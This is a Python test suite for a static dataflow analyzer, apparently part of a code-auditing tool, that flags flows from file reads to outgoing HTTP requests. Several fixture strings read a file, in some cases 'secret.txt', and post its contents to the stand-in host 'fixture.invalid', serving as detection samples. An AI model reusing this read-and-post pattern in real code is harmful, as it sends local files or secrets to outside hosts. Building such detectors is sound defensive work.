from __future__ import annotations

import ast
import csv
import sys
import tempfile
import unittest
from pathlib import Path

import pyarrow.parquet as pq

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "src"))

from auditor.graph.mg1_ast import build_mg1_graph
from auditor.graph.mg2_builder import build_mg2a_operations
from auditor.graph.mg2_operations import extract_operations_from_source
from auditor.graph.mg2_dataflow import AnalysisBudgetExceeded, analyze_source_dataflow
from auditor.graph.mg2b_builder import build_mg2b_dataflow
from auditor.graph.mg2b_contracts import FlowStatus
from auditor.graph.mg2b_validation import validate_dataflow_rows, validate_mg2b_directory
from tests.test_graph_mg1 import create_fixture


def operations_for(source: str, case_id: str = "case_1", relative_path: str = "main.py"):
    tree = ast.parse(source)
    call_ids = {}
    for index, node in enumerate(item for item in ast.walk(tree) if isinstance(item, ast.Call)):
        call_ids[(node.lineno, node.end_lineno or node.lineno, node.col_offset, node.end_col_offset)] = f"ast-call-{index}"
    operations, _ = extract_operations_from_source(case_id=case_id, relative_path=relative_path, file_sha256="a" * 64, text=source, call_ids=call_ids)
    return operations


def analyze(source: str):
    operations = operations_for(source)
    flows, stats = analyze_source_dataflow(case_id="case_1", relative_path="main.py", file_sha256="a" * 64, text=source, operations=operations)
    return operations, flows, stats


class MG2BAnalysisTests(unittest.TestCase):
    def test_direct_assignment_propagation(self) -> None:
        _, flows, _ = analyze("from pathlib import Path\nimport requests\ndata = Path('input.txt').read_text()\nrequests.post('https://fixture.invalid', data=data)\n")
        self.assertEqual(len(flows), 1)
        self.assertEqual(flows[0]["flow_status"], FlowStatus.STATICALLY_SUPPORTED.value)

    def test_multistep_local_propagation_and_evidence_path(self) -> None:
        _, flows, _ = analyze("from pathlib import Path\nimport requests\na = Path('input.txt').read_bytes()\nb = a\npayload = {'value': b}\nrequests.post('https://fixture.invalid', json=payload)\n")
        self.assertEqual(len(flows), 1)
        self.assertIn("Assign:L3-L3", flows[0]["supporting_evidence_refs"])
        self.assertIn("Assign:L5-L5", flows[0]["supporting_evidence_refs"])

    def test_receiver_call_propagation_is_uncertain(self) -> None:
        _, flows, _ = analyze("import requests\nhandle = open('input.txt')\ndata = handle.read()\nrequests.post('https://fixture.invalid', data=data)\n")
        self.assertEqual(len(flows), 1)
        self.assertEqual(flows[0]["flow_status"], FlowStatus.POSSIBLE_BUT_UNRESOLVED.value)
        self.assertIn("call_return_semantics_unresolved", flows[0]["limitations"])

    def test_reassignment_kills_prior_definition(self) -> None:
        _, flows, _ = analyze("from pathlib import Path\nimport requests\ndata = Path('secret.txt').read_text()\ndata = 'hello'\nrequests.post('https://fixture.invalid', data=data)\n")
        self.assertEqual(flows, [])

    def test_independent_source_and_sink_do_not_create_flow(self) -> None:
        _, flows, _ = analyze("from pathlib import Path\nimport requests\nsecret = Path('secret.txt').read_text()\nrequests.post('https://fixture.invalid', data='hello')\n")
        self.assertEqual(flows, [])

    def test_branch_and_loop_merges_are_uncertain(self) -> None:
        branch = "from pathlib import Path\nimport requests\nif condition:\n    data = Path('input.txt').read_text()\nrequests.post('https://fixture.invalid', data=data)\n"
        _, branch_flows, _ = analyze(branch)
        self.assertEqual(branch_flows[0]["flow_status"], FlowStatus.POSSIBLE_BUT_UNRESOLVED.value)
        self.assertIn("branch_merge", branch_flows[0]["limitations"])
        loop = "from pathlib import Path\nimport requests\nfor item in items:\n    data = Path(item).read_text()\nrequests.post('https://fixture.invalid', data=data)\n"
        _, loop_flows, _ = analyze(loop)
        self.assertEqual(loop_flows[0]["flow_status"], FlowStatus.POSSIBLE_BUT_UNRESOLVED.value)
        self.assertIn("loop_may_not_execute", loop_flows[0]["limitations"])

    def test_function_arguments_do_not_create_interprocedural_flow(self) -> None:
        _, flows, stats = analyze("from pathlib import Path\nimport requests\ndef send(data):\n    requests.post('https://fixture.invalid', data=data)\nsecret = Path('input.txt').read_text()\nsend(secret)\n")
        self.assertEqual(flows, [])
        self.assertGreaterEqual(stats["scope_count"], 2)

    def test_unsupported_container_mutation_does_not_invent_flow(self) -> None:
        _, flows, stats = analyze("from pathlib import Path\nimport requests\nbox = {}\nbox['value'] = Path('input.txt').read_text()\nrequests.post('https://fixture.invalid', data=box['value'])\n")
        self.assertEqual(flows, [])
        self.assertGreater(stats["unsupported_construct_count"], 0)

    def test_missing_source_or_sink_has_no_flow(self) -> None:
        self.assertEqual(analyze("import requests\nrequests.post('https://fixture.invalid', data='hello')\n")[1], [])
        self.assertEqual(analyze("from pathlib import Path\ndata = Path('input.txt').read_text()\n")[1], [])

    def test_stable_flow_ids(self) -> None:
        source = "from pathlib import Path\nimport requests\ndata = Path('input.txt').read_text()\nrequests.post('https://fixture.invalid', data=data)\n"
        self.assertEqual([row["flow_id"] for row in analyze(source)[1]], [row["flow_id"] for row in analyze(source)[1]])

    def test_statement_budget_is_explicit(self) -> None:
        source = "value = 1\nother = 2\n"
        with self.assertRaises(AnalysisBudgetExceeded):
            analyze_source_dataflow(case_id="case_1", relative_path="main.py", file_sha256="a" * 64, text=source, operations=[], max_statements_per_scope=1)

    def test_cross_case_reference_is_rejected(self) -> None:
        source = "from pathlib import Path\nimport requests\ndata = Path('input.txt').read_text()\nrequests.post('https://fixture.invalid', data=data)\n"
        operations, flows, _ = analyze(source)
        bad_operations = [dict(row) for row in operations]
        sink_id = flows[0]["sink_operation_id"]
        next(row for row in bad_operations if row["operation_id"] == sink_id)["case_id"] = "case_2"
        report = validate_dataflow_rows(flows, [], bad_operations)
        self.assertEqual(report["status"], "invalid")
        self.assertGreater(report["cross_case_flow_count"], 0)


class MG2BBuilderTests(unittest.TestCase):
    def test_builder_artifacts_and_validation(self) -> None:
        source = "from pathlib import Path\nimport requests\ndata = Path('input.txt').read_text()\nrequests.post('https://fixture.invalid', data=data)\n"
        with tempfile.TemporaryDirectory() as temporary:
            root = Path(temporary)
            p1_dir, archive_path, mg0_dir = create_fixture(root, {("case_1", "main.py"): source, ("case_2", "SKILL.md"): "No Python operations.\n"})
            mg1_dir = root / "mg1"
            build_mg1_graph(mg0_dir=mg0_dir, p1_dir=p1_dir, archive_path=archive_path, output_dir=mg1_dir, protected_dataset_root=root / "protected")
            mg2a_dir = root / "mg2a"
            build_mg2a_operations(mg1_dir=mg1_dir, p1_dir=p1_dir, archive_path=archive_path, output_dir=mg2a_dir, protected_dataset_root=root / "protected")
            output = root / "mg2b"
            result = build_mg2b_dataflow(mg2a_dir=mg2a_dir, p1_dir=p1_dir, archive_path=archive_path, output_dir=output, protected_dataset_root=root / "protected")
            self.assertEqual(result["validation_status"], "valid")
            self.assertEqual(result["flow_count"], 1)
            for name in ("dataflow_candidates.parquet", "dataflow_edges.parquet", "dataflow_coverage.csv", "dataflow_manifest.json", "dataflow_validation.json"):
                self.assertTrue((output / name).is_file(), name)
            self.assertEqual(len(pq.read_table(output / "dataflow_edges.parquet")), 1)
            with (output / "dataflow_coverage.csv").open(encoding="utf-8", newline="") as handle:
                coverage = {row["case_id"]: row for row in csv.DictReader(handle)}
            self.assertEqual(coverage["case_1"]["statically_supported_flow_count"], "1")
            self.assertEqual(coverage["case_2"]["not_observed_scope_count"], "1")
            self.assertEqual(validate_mg2b_directory(output, mg2a_dir)["status"], "valid")


if __name__ == "__main__":
    unittest.main()
